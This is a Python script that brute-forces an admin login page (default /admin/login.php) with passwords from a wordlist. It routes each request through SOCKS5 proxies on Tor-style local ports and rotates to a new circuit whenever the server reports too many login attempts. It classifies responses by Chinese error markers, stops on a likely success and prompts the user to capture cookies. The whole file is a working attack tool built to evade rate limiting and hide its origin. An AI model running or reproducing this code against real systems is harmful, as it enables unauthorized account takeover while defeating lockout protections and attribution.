#!/usr/bin/env python3
"""Threaded admin-login probe with per-exit budget rotation.

Usage:
  python3 login_gate_brute.py --ip 1.2.3.4 --user admin --wordlist pw.txt \
      --ports 9050,9060,9070 --threads 4 [--path /admin/login.php] [--no-host]

Classifies by body markers. Non-wrong responses are printed and the OTHER
passwords are written to other.txt for a clean 1-thread retest.
"""
import argparse
import concurrent.futures as cf
import random
import string
import sys
import time

import socks


def newtag():
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(12))


def post(args, user, pw, tag, port):
    s = socks.socksocket()
    s.set_proxy(socks.SOCKS5, "127.0.0.1", port, username=tag, password="x")
    s.settimeout(args.timeout)
    s.connect((args.ip, args.port))
    body = "username=" + user + "&password=" + pw
    req = "POST " + args.path + " HTTP/1.0\r\nUser-Agent: Mozilla/5.0\r\n"
    if not args.no_host:
        req += "Host: " + (args.host or args.ip) + "\r\n"
    req += ("Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: %d\r\n\r\n" % len(body)) + body
    s.sendall(req.encode())
    data = b""
    while True:
        try:
            chunk = s.recv(8192)
        except Exception:
            break
        if not chunk:
            break
        data += chunk
    s.close()
    text = data.decode("utf-8", "ignore")
    head, _, body = text.partition("\r\n\r\n")
    status = head.split("\r\n")[0] if head else ""
    loc = ""
    for line in head.split("\r\n"):
        if line.lower().startswith("location:"):
            loc = line.split(":", 1)[1].strip()
    if args.rate_marker in body:
        return "RATE", status, loc, body
    if args.wrong_marker in body:
        return "WRONG", status, loc, body
    if "302" in status or loc:
        return "SUCCESS?", status, loc, body
    return "OTHER", status, loc, body


def worker(args, chunk):
    tag = newtag()
    port = random.choice(args.ports)
    used = 0
    out = []
    for pw in chunk:
        for _ in range(3):
            if used >= args.per_circuit:
                tag, port, used = newtag(), random.choice(args.ports), 0
            try:
                msg, status, loc, body = post(args, args.user, pw, tag, port)
            except Exception:
                tag, port, used = newtag(), random.choice(args.ports), 0
                continue
            used += 1
            if msg == "RATE":
                tag, port, used = newtag(), random.choice(args.ports), 0
                continue
            out.append((pw, msg, status, loc, body[:400]))
            break
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--path", default="/admin/login.php")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--wordlist", required=True)
    ap.add_argument("--ports", default="9050")
    ap.add_argument("--threads", type=int, default=2)
    ap.add_argument("--per-circuit", type=int, default=4)
    ap.add_argument("--host", default="")
    ap.add_argument("--no-host", action="store_true")
    ap.add_argument("--wrong-marker", default="用户名或密码错误")
    ap.add_argument("--rate-marker", default="登录尝试过多")
    ap.add_argument("--timeout", type=float, default=20)
    ap.add_argument("--other-out", default="other.txt")
    args = ap.parse_args()
    args.ports = [int(x) for x in args.ports.split(",") if x]
    pws = [l.rstrip("\n") for l in open(args.wordlist, encoding="utf-8", errors="ignore") if l.strip()]
    host = "<none>" if args.no_host else (args.host or args.ip)
    print("target=%s:%s%s user=%s pws=%d ports=%s threads=%d per_circuit=%d host=%s"
          % (args.ip, args.port, args.path, args.user, len(pws), args.ports,
             args.threads, args.per_circuit, host), flush=True)
    chunks = [pws[i::args.threads] for i in range(args.threads)]
    start = time.time()
    processed = 0
    other = []
    with cf.ThreadPoolExecutor(args.threads) as ex:
        for chunk, part in zip(chunks, ex.map(lambda c: worker(args, c), chunks)):
            processed += len(chunk)
            for pw, msg, status, loc, body in part:
                print("RESULT", msg, status, loc, repr(pw), body[:160].replace("\r\n", " | "), flush=True)
                if msg == "OTHER":
                    other.append(pw)
                if msg == "SUCCESS?":
                    with open(args.other_out, "w", encoding="utf-8") as fh:
                        fh.write("\n".join(other) + ("\n" if other else ""))
                    print("SUCCESS candidate: retest by hand and capture cookies", flush=True)
                    sys.exit(0)
            print("progress %d/%d %.1fs" % (processed, len(pws), time.time() - start), flush=True)
    with open(args.other_out, "w", encoding="utf-8") as fh:
        fh.write("\n".join(other) + ("\n" if other else ""))
    print("done %.1fs other=%d -> %s" % (time.time() - start, len(other), args.other_out), flush=True)


if __name__ == "__main__":
    main()
